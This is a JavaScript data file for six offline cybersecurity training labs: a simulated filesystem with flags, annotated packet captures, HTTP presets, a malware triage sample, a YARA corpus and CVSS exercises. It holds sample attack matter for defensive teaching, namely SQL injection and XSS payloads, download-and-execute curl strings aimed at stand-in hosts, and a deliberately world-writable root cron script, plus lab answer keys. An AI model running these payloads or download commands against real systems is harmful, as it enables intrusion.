// All data powering the 6 offline interactive cybersecurity labs

export const TERMINAL_FILESYSTEM = {
  '/': { type: 'dir', perms: 'drwxr-xr-x', owner: 'root', group: 'root', children: ['home', 'etc', 'var', 'opt', 'tmp', 'usr'] },
  '/home': { type: 'dir', perms: 'drwxr-xr-x', owner: 'root', group: 'root', children: ['analyst'] },
  '/home/analyst': {
    type: 'dir',
    perms: 'drwxr-x---',
    owner: 'analyst',
    group: 'analyst',
    children: ['notes.txt', '.hidden_hint', 'suspicious.bin'],
  },
  '/home/analyst/notes.txt': {
    type: 'file',
    perms: '-rw-r--r--',
    owner: 'analyst',
    group: 'analyst',
    content: `FieldSec Lab Briefing
=====================
Target internal host: 10.10.20.14 (authorized lab scope)
Tasks:
1. Check hidden files in /home/analyst
2. Audit auth logs in /var/log/auth.log for brute-force IP
3. Find SUID binaries with: find / -perm -4000
4. Enumerate open ports on 10.10.20.14 with: nmap -sV 10.10.20.14
5. Inspect HTTP headers using: curl -I http://10.10.20.14
6. Triage /home/analyst/suspicious.bin using strings and sha256sum`,
  },
  '/home/analyst/.hidden_hint': {
    type: 'file',
    perms: '-rw-------',
    owner: 'analyst',
    group: 'analyst',
    content: 'HINT: Check /opt/backup/backup.conf and /var/log/auth.log carefully.\nAlso run `sudo -l` to review delegated privileges.',
  },
  '/home/analyst/suspicious.bin': {
    type: 'file',
    perms: '-rwxr-xr-x',
    owner: 'analyst',
    group: 'analyst',
    sha256: 'd8a9c4e1b722f0a5c6443d9f1a8e7c33059b4f12e89d01a37b4c2e1f98d4a7c2',
    fileInfo: 'ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, stripped',
    strings: [
      '/lib64/ld-linux-x86-64.so.2',
      'libc.so.6',
      'socket',
      'connect',
      '/tmp/.svc_cache',
      'http://198.51.100.44:8080/beacon',
      'Mozilla/5.0 (compatible; SyncAgent)',
      'FLAG{STATIC_TRIAGE_FIRST}',
    ],
    content: '[binary ELF executable — use `file`, `strings`, or `sha256sum` to inspect safely]',
  },
  '/etc': { type: 'dir', perms: 'drwxr-xr-x', owner: 'root', group: 'root', children: ['passwd', 'crontab', 'hostname'] },
  '/etc/hostname': { type: 'file', perms: '-rw-r--r--', owner: 'root', group: 'root', content: 'fieldsec-lab01' },
  '/etc/passwd': {
    type: 'file',
    perms: '-rw-r--r--',
    owner: 'root',
    group: 'root',
    content: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
svc_backup:x:1001:1001:Backup Service:/opt/backup:/bin/sh
analyst:x:1000:1000:FieldSec Analyst:/home/analyst:/bin/bash`,
  },
  '/etc/crontab': {
    type: 'file',
    perms: '-rw-r--r--',
    owner: 'root',
    group: 'root',
    content: `# /etc/crontab: system-wide crontab
*/5 * * * * root /opt/backup/rotate.sh`,
  },
  '/opt': { type: 'dir', perms: 'drwxr-xr-x', owner: 'root', group: 'root', children: ['backup'] },
  '/opt/backup': { type: 'dir', perms: 'drwxr-xr-x', owner: 'root', group: 'root', children: ['backup.conf', 'rotate.sh'] },
  '/opt/backup/backup.conf': {
    type: 'file',
    perms: '-rw-r--r--',
    owner: 'root',
    group: 'root',
    content: `BACKUP_TARGET=/var/backups/app
RETENTION_DAYS=14
# WARNING: Never store plaintext credentials in world-readable configs
FLAG=FIELDSEC{READ_PERMISSIONS_0640}`,
  },
  '/opt/backup/rotate.sh': {
    type: 'file',
    perms: '-rwxrwxrwx',
    owner: 'root',
    group: 'root',
    content: `#!/bin/bash
# Misconfiguration: world-writable script executed every 5 min by root!
tar -czf /var/backups/app.tar.gz /var/www/html`,
  },
  '/var': { type: 'dir', perms: 'drwxr-xr-x', owner: 'root', group: 'root', children: ['log'] },
  '/var/log': { type: 'dir', perms: 'drwxr-xr-x', owner: 'root', group: 'root', children: ['auth.log'] },
  '/var/log/auth.log': {
    type: 'file',
    perms: '-rw-r-----',
    owner: 'root',
    group: 'analyst',
    content: `Dec 25 08:11:02 fieldsec-lab01 sshd[1204]: Failed password for invalid user admin from 203.0.113.77 port 52411 ssh2
Dec 25 08:11:05 fieldsec-lab01 sshd[1204]: Failed password for invalid user admin from 203.0.113.77 port 52418 ssh2
Dec 25 08:11:08 fieldsec-lab01 sshd[1204]: Failed password for root from 203.0.113.77 port 52424 ssh2
Dec 25 08:11:12 fieldsec-lab01 sshd[1204]: Failed password for root from 203.0.113.77 port 52431 ssh2
Dec 25 08:12:40 fieldsec-lab01 sshd[1255]: Accepted publickey for analyst from 10.10.20.5 port 49812 ssh2
Dec 25 08:15:10 fieldsec-lab01 sudo: analyst : TTY=pts/0 ; PWD=/home/analyst ; USER=root ; COMMAND=/usr/bin/find`,
  },
  '/tmp': { type: 'dir', perms: 'drwxrwxrwt', owner: 'root', group: 'root', children: [] },
  '/usr': { type: 'dir', perms: 'drwxr-xr-x', owner: 'root', group: 'root', children: ['bin', 'local'] },
  '/usr/bin': { type: 'dir', perms: 'drwxr-xr-x', owner: 'root', group: 'root', children: ['passwd', 'sudo', 'find', 'python3'] },
  '/usr/bin/passwd': { type: 'file', perms: '-rwsr-xr-x', owner: 'root', group: 'root', content: '[ELF binary]' },
  '/usr/bin/sudo': { type: 'file', perms: '-rwsr-xr-x', owner: 'root', group: 'root', content: '[ELF binary]' },
  '/usr/bin/find': { type: 'file', perms: '-rwxr-xr-x', owner: 'root', group: 'root', content: '[ELF binary]' },
  '/usr/bin/python3': { type: 'file', perms: '-rwxr-xr-x', owner: 'root', group: 'root', content: '[ELF binary]' },
  '/usr/local': { type: 'dir', perms: 'drwxr-xr-x', owner: 'root', group: 'root', children: ['bin'] },
  '/usr/local/bin': { type: 'dir', perms: 'drwxr-xr-x', owner: 'root', group: 'root', children: ['audit_helper'] },
  '/usr/local/bin/audit_helper': { type: 'file', perms: '-rwsr-xr-x', owner: 'root', group: 'root', content: '[Custom SUID root binary — audit carefully!]' },
}

export const TERMINAL_MISSIONS = [
  { id: 'm-hidden', title: 'List hidden files in your home directory', hint: 'Try `ls -la` inside /home/analyst', check: (cmd) => /ls\s+-[a-z]*a/i.test(cmd) },
  { id: 'm-auth', title: 'Identify the brute-force IP in auth.log', hint: 'Try `grep "Failed password" /var/log/auth.log` or `cat /var/log/auth.log`', check: (cmd) => /(cat|grep).*auth\.log/i.test(cmd) },
  { id: 'm-suid', title: 'Locate SUID binaries on the system', hint: 'Run `find / -perm -4000`', check: (cmd) => /find\s+\/.*4000/i.test(cmd) },
  { id: 'm-sudo', title: 'Check delegated sudo privileges', hint: 'Run `sudo -l`', check: (cmd) => /^sudo\s+-l/i.test(cmd.trim()) },
  { id: 'm-nmap', title: 'Enumerate open services on 10.10.20.14', hint: 'Run `nmap -sV 10.10.20.14`', check: (cmd) => /^nmap\s+.*10\.10\.20\.14/i.test(cmd.trim()) },
  { id: 'm-strings', title: 'Statically triage suspicious.bin for strings', hint: 'Run `strings suspicious.bin`', check: (cmd) => /strings\s+.*suspicious\.bin/i.test(cmd) },
]

export const PCAP_PACKETS = [
  { id: 1, time: '0.000120', src: '10.10.20.5', dst: '10.10.20.14', proto: 'ARP', length: 42, info: 'Who has 10.10.20.14? Tell 10.10.20.5', flags: '', suspicious: false, layers: { ethernet: 'Src: 00:1a:2b:3c:4d:05 -> Dst: ff:ff:ff:ff:ff:ff', arp: 'Opcode: request (1), Sender MAC: 00:1a:2b:3c:4d:05' }, ascii: '.......\n...\n..' },
  { id: 2, time: '0.000480', src: '10.10.20.14', dst: '10.10.20.5', proto: 'ARP', length: 42, info: '10.10.20.14 is at 00:1a:2b:3c:4d:14', flags: '', suspicious: false, layers: { ethernet: 'Src: 00:1a:2b:3c:4d:14 -> Dst: 00:1a:2b:3c:4d:05', arp: 'Opcode: reply (2), Sender IP: 10.10.20.14' }, ascii: '......<M....' },
  { id: 3, time: '0.214002', src: '10.10.20.88', dst: '10.10.20.14', proto: 'TCP', length: 58, port: 22, info: '51822 → 22 [SYN] Seq=0 Win=1024', flags: 'SYN', suspicious: true, note: 'Part of rapid sequential SYN scan', layers: { ip: 'Src: 10.10.20.88, Dst: 10.10.20.14, TTL: 64', tcp: 'SrcPort: 51822, DstPort: 22, Flags: 0x002 (SYN)' }, ascii: '.....E..2...' },
  { id: 4, time: '0.214190', src: '10.10.20.88', dst: '10.10.20.14', proto: 'TCP', length: 58, port: 80, info: '51823 → 80 [SYN] Seq=0 Win=1024', flags: 'SYN', suspicious: true, note: 'Part of rapid sequential SYN scan', layers: { ip: 'Src: 10.10.20.88, Dst: 10.10.20.14, TTL: 64', tcp: 'SrcPort: 51823, DstPort: 80, Flags: 0x002 (SYN)' }, ascii: '.....E..P...' },
  { id: 5, time: '0.214311', src: '10.10.20.88', dst: '10.10.20.14', proto: 'TCP', length: 58, port: 445, info: '51824 → 445 [SYN] Seq=0 Win=1024', flags: 'SYN', suspicious: true, note: 'Part of rapid sequential SYN scan', layers: { ip: 'Src: 10.10.20.88, Dst: 10.10.20.14, TTL: 64', tcp: 'SrcPort: 51824, DstPort: 445, Flags: 0x002 (SYN)' }, ascii: '.....E......' },
  { id: 6, time: '0.214590', src: '10.10.20.14', dst: '10.10.20.88', proto: 'TCP', length: 58, port: 445, info: '445 → 51824 [RST, ACK] Seq=1 Ack=1', flags: 'RST,ACK', suspicious: false, layers: { ip: 'Src: 10.10.20.14, Dst: 10.10.20.88, TTL: 64', tcp: 'SrcPort: 445, DstPort: 51824, Flags: 0x014 (RST, ACK)' }, ascii: 'port 445 closed' },
  { id: 7, time: '0.214620', src: '10.10.20.14', dst: '10.10.20.88', proto: 'TCP', length: 60, port: 80, info: '80 → 51823 [SYN, ACK] Seq=0 Ack=1', flags: 'SYN,ACK', suspicious: false, layers: { ip: 'Src: 10.10.20.14, Dst: 10.10.20.88, TTL: 64', tcp: 'SrcPort: 80, DstPort: 51823, Flags: 0x012 (SYN, ACK)' }, ascii: 'port 80 open' },
  { id: 8, time: '1.102344', src: '10.10.20.5', dst: '10.10.20.1', proto: 'DNS', length: 74, port: 53, info: 'Standard query 0x4f1a A portal.corp.local', flags: '', suspicious: false, layers: { ip: 'Src: 10.10.20.5, Dst: 10.10.20.1', udp: 'SrcPort: 54012, DstPort: 53', dns: 'Query: portal.corp.local (A)' }, ascii: '.portal.corp.local..' },
  { id: 9, time: '1.448002', src: '10.10.20.14', dst: '10.10.20.1', proto: 'DNS', length: 128, port: 53, info: 'Standard query 0x89c2 TXT 646263726564733d733363726574.exfil-sync.test', flags: '', suspicious: true, note: 'High-entropy hex subdomain — DNS tunneling / exfiltration', layers: { ip: 'Src: 10.10.20.14, Dst: 10.10.20.1', udp: 'SrcPort: 60211, DstPort: 53', dns: 'Query: 646263726564733d733363726574.exfil-sync.test (TXT)' }, ascii: '646263726564733d733363726574.exfil-sync.test -> decodes to "dbcreds=s3cret"' },
  { id: 10, time: '2.008910', src: '10.10.20.5', dst: '10.10.20.14', proto: 'HTTP', length: 248, port: 80, method: 'POST', info: 'POST /login HTTP/1.1 (application/x-www-form-urlencoded)', flags: 'PSH,ACK', suspicious: true, note: 'Cleartext credentials transmitted over unencrypted HTTP', layers: { ip: 'Src: 10.10.20.5, Dst: 10.10.20.14', tcp: 'SrcPort: 49901, DstPort: 80', http: 'POST /login HTTP/1.1 | Host: portal.corp.local' }, ascii: 'POST /login HTTP/1.1\r\nHost: portal.corp.local\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nuser=ops_admin&pass=Winter2026!' },
  { id: 11, time: '2.011400', src: '10.10.20.14', dst: '10.10.20.5', proto: 'HTTP', length: 182, port: 80, info: 'HTTP/1.1 302 Found (Set-Cookie: sid=demo9182)', flags: 'PSH,ACK', suspicious: false, layers: { ip: 'Src: 10.10.20.14, Dst: 10.10.20.5', tcp: 'SrcPort: 80, DstPort: 49901', http: '302 Found | Location: /dashboard | Missing HttpOnly/Secure' }, ascii: 'HTTP/1.1 302 Found\r\nLocation: /dashboard\r\nSet-Cookie: sid=demo9182' },
  { id: 12, time: '3.012881', src: '10.10.20.99', dst: '10.10.20.5', proto: 'ARP', length: 42, info: 'Gratuitous ARP: 10.10.20.1 is at de:ad:be:ef:00:99 (duplicate!)', flags: '', suspicious: true, note: 'ARP spoofing attempt claiming gateway IP 10.10.20.1', layers: { ethernet: 'Src: de:ad:be:ef:00:99 -> Dst: 00:1a:2b:3c:4d:05', arp: 'Opcode: reply (2), Sender IP: 10.10.20.1 (gateway impersonation)' }, ascii: '10.10.20.1 -> de:ad:be:ef:00:99' },
  { id: 13, time: '4.110022', src: '10.10.20.14', dst: '198.51.100.44', proto: 'TLS', length: 214, port: 443, info: 'Client Hello (SNI=cdn-telemetry-check.test)', flags: 'PSH,ACK', suspicious: false, layers: { ip: 'Src: 10.10.20.14, Dst: 198.51.100.44', tcp: 'SrcPort: 54120, DstPort: 443', tls: 'TLSv1.3 Client Hello | SNI: cdn-telemetry-check.test' }, ascii: 'ClientHello cdn-telemetry-check.test' },
  { id: 14, time: '14.112000', src: '10.10.20.14', dst: '198.51.100.44', proto: 'TLS', length: 214, port: 443, info: 'Client Hello (SNI=cdn-telemetry-check.test) — +10.00s beacon', flags: 'PSH,ACK', suspicious: true, note: 'Strict 10-second periodic callback matching automated C2 beacon', layers: { ip: 'Src: 10.10.20.14, Dst: 198.51.100.44', tcp: 'SrcPort: 54124, DstPort: 443', tls: 'TLSv1.3 Client Hello | Delta: 10.00s (low jitter)' }, ascii: 'Beacon interval: 10.00s -> cdn-telemetry-check.test' },
]

export const PCAP_CHALLENGES = [
  { id: 'c-syn', title: 'Filter for SYN scan probes and locate the scanner IP', filterHint: 'tcp.flags.syn == 1', answerIp: '10.10.20.88' },
  { id: 'c-dns', title: 'Inspect DNS traffic to find the exfiltration apex domain', filterHint: 'dns', answerIp: 'exfil-sync.test' },
  { id: 'c-http', title: 'Find the cleartext HTTP POST login packet', filterHint: 'http.request.method == "POST"', answerIp: 'Winter2026!' },
  { id: 'c-arp', title: 'Identify the spoofed MAC claiming the gateway IP', filterHint: 'arp', answerIp: 'de:ad:be:ef:00:99' },
]

export const HTTP_PRESETS = [
  {
    id: 'preset-ok',
    label: 'Baseline Profile API',
    method: 'GET',
    path: '/api/v1/profile',
    headers: 'Authorization: Bearer user_1041_token\nAccept: application/json',
    body: '',
  },
  {
    id: 'preset-idor',
    label: 'Test IDOR (Invoice #1042)',
    method: 'GET',
    path: '/api/v1/invoices/1042',
    headers: 'Authorization: Bearer user_1041_token\nAccept: application/json',
    body: '',
  },
  {
    id: 'preset-sqli',
    label: 'Inspect SQLi Login Handling',
    method: 'POST',
    path: '/api/v1/login',
    headers: 'Content-Type: application/json',
    body: '{\n  "username": "admin\' OR \'1\'=\'1",\n  "password": "invalid"\n}',
  },
  {
    id: 'preset-xss',
    label: 'Reflected Search Parameter',
    method: 'GET',
    path: '/search?q=<script>alert(1)</script>',
    headers: 'Accept: text/html',
    body: '',
  },
  {
    id: 'preset-admin',
    label: 'Missing Auth Token',
    method: 'GET',
    path: '/api/v1/admin/audit',
    headers: 'Accept: application/json',
    body: '',
  },
]

export const BINARY_SAMPLE = {
  filename: 'sync_agent_sample.elf',
  format: 'ELF 64-bit LSB executable (x86-64)',
  sizeBytes: 42864,
  sha256: 'd8a9c4e1b722f0a5c6443d9f1a8e7c33059b4f12e89d01a37b4c2e1f98d4a7c2',
  stripped: true,
  sections: [
    { name: '.text', size: 12480, flags: 'AX (alloc, exec)', entropy: 6.14 },
    { name: '.rodata', size: 4120, flags: 'A (read-only)', entropy: 4.82 },
    { name: '.data', size: 1024, flags: 'WA (write, alloc)', entropy: 3.12 },
    { name: '.cfg_blob', size: 18432, flags: 'A (read-only)', entropy: 7.84 },
    { name: '.bss', size: 6808, flags: 'WA (zero-init)', entropy: 0.0 },
  ],
  imports: [
    { name: 'socket', library: 'libc.so.6', risk: 'Medium', note: 'Creates network socket' },
    { name: 'connect', library: 'libc.so.6', risk: 'Medium', note: 'Opens outbound TCP connection' },
    { name: 'system', library: 'libc.so.6', risk: 'High', note: 'Executes shell commands' },
    { name: 'dlopen', library: 'libdl.so.2', risk: 'High', note: 'Loads shared objects dynamically at runtime' },
    { name: 'ptrace', library: 'libc.so.6', risk: 'High', note: 'Often abused as an anti-debugging check (PTRACE_TRACEME)' },
    { name: 'fgets', library: 'libc.so.6', risk: 'Low', note: 'Reads line input' },
  ],
  strings: [
    'ELF',
    '/lib64/ld-linux-x86-64.so.2',
    '/tmp/.svc_cache',
    'http://198.51.100.44:8080/beacon',
    'Mozilla/5.0 (compatible; SyncAgent)',
    'curl -fsSL %s -o /tmp/.svc_cache',
    'PTRACE_CHECK_FAIL',
    'auth_ok_granted',
  ],
  disassembly: `0000000000401210 <check_beacon_key>:
  401210:  push   rbp
  401211:  mov    rbp, rsp
  401214:  sub    rsp, 0x20
  401218:  mov    QWORD PTR [rbp-0x18], rdi   ; user input buffer
  40121c:  call   ptrace@plt                  ; anti-debug trap
  401221:  test   rax, rax
  401224:  js     401248 <exit_quietly>       ; debugger detected -> abort
  401226:  mov    rdi, QWORD PTR [rbp-0x18]
  40122a:  lea    rsi, [rip+0x1da]            ; "/tmp/.svc_cache"
  401231:  call   strcmp@plt
  401236:  test   eax, eax
  401238:  jne    401248 <exit_quietly>
  40123a:  mov    eax, 0x1                    ; key valid
  40123f:  leave
  401240:  ret`,
}

export const YARA_TEST_CORPUS = [
  {
    id: 'corpus-malware',
    name: 'sync_agent_sample.elf',
    truth: 'Malicious',
    content: 'ELF\x00/tmp/.svc_cache\x00Mozilla/5.0 (compatible; SyncAgent)\x00curl -fsSL http://198.51.100.44:8080/beacon\x00PTRACE_CHECK_FAIL',
  },
  {
    id: 'corpus-dropper',
    name: 'updater_stage2.bin',
    truth: 'Malicious',
    content: 'ELF\x00/tmp/.svc_cache\x00curl -fsSL http://203.0.113.99/update\x00chmod +x /tmp/.svc_cache',
  },
  {
    id: 'corpus-clean-1',
    name: 'nginx_worker.elf',
    truth: 'Clean',
    content: 'ELF\x00/etc/nginx/nginx.conf\x00HTTP/1.1 200 OK\x00worker_connections 1024\x00Mozilla/5.0',
  },
  {
    id: 'corpus-clean-2',
    name: 'backup_cli.elf',
    truth: 'Clean',
    content: 'ELF\x00/var/backups/archive.tar.gz\x00sha256sum\x00retention_days=14',
  },
]

export const CVSS_SCENARIOS = [
  {
    id: 'cvss-1',
    title: 'Unauthenticated Remote Code Execution on Public Web API',
    description: 'An internet-facing JSON endpoint accepts unsanitized commands with no login, no user click, and grants full root execution inside the host OS.',
    expected: { AV: 'N', AC: 'L', PR: 'N', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H' },
    expectedScore: 9.8,
  },
  {
    id: 'cvss-2',
    title: 'Authenticated Stored XSS Affecting Admin Console',
    description: 'A standard logged-in user injects JavaScript into a support ticket viewed later by an administrator, crossing into the browser session scope.',
    expected: { AV: 'N', AC: 'L', PR: 'L', UI: 'R', S: 'C', C: 'L', I: 'L', A: 'N' },
    expectedScore: 5.4,
  },
  {
    id: 'cvss-3',
    title: 'Local Privilege Escalation via World-Writable Root Cron Script',
    description: 'A local low-privilege user edits /opt/backup/rotate.sh which root executes every five minutes, gaining full system confidentiality, integrity, and availability impact.',
    expected: { AV: 'L', AC: 'L', PR: 'L', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H' },
    expectedScore: 7.8,
  },
]
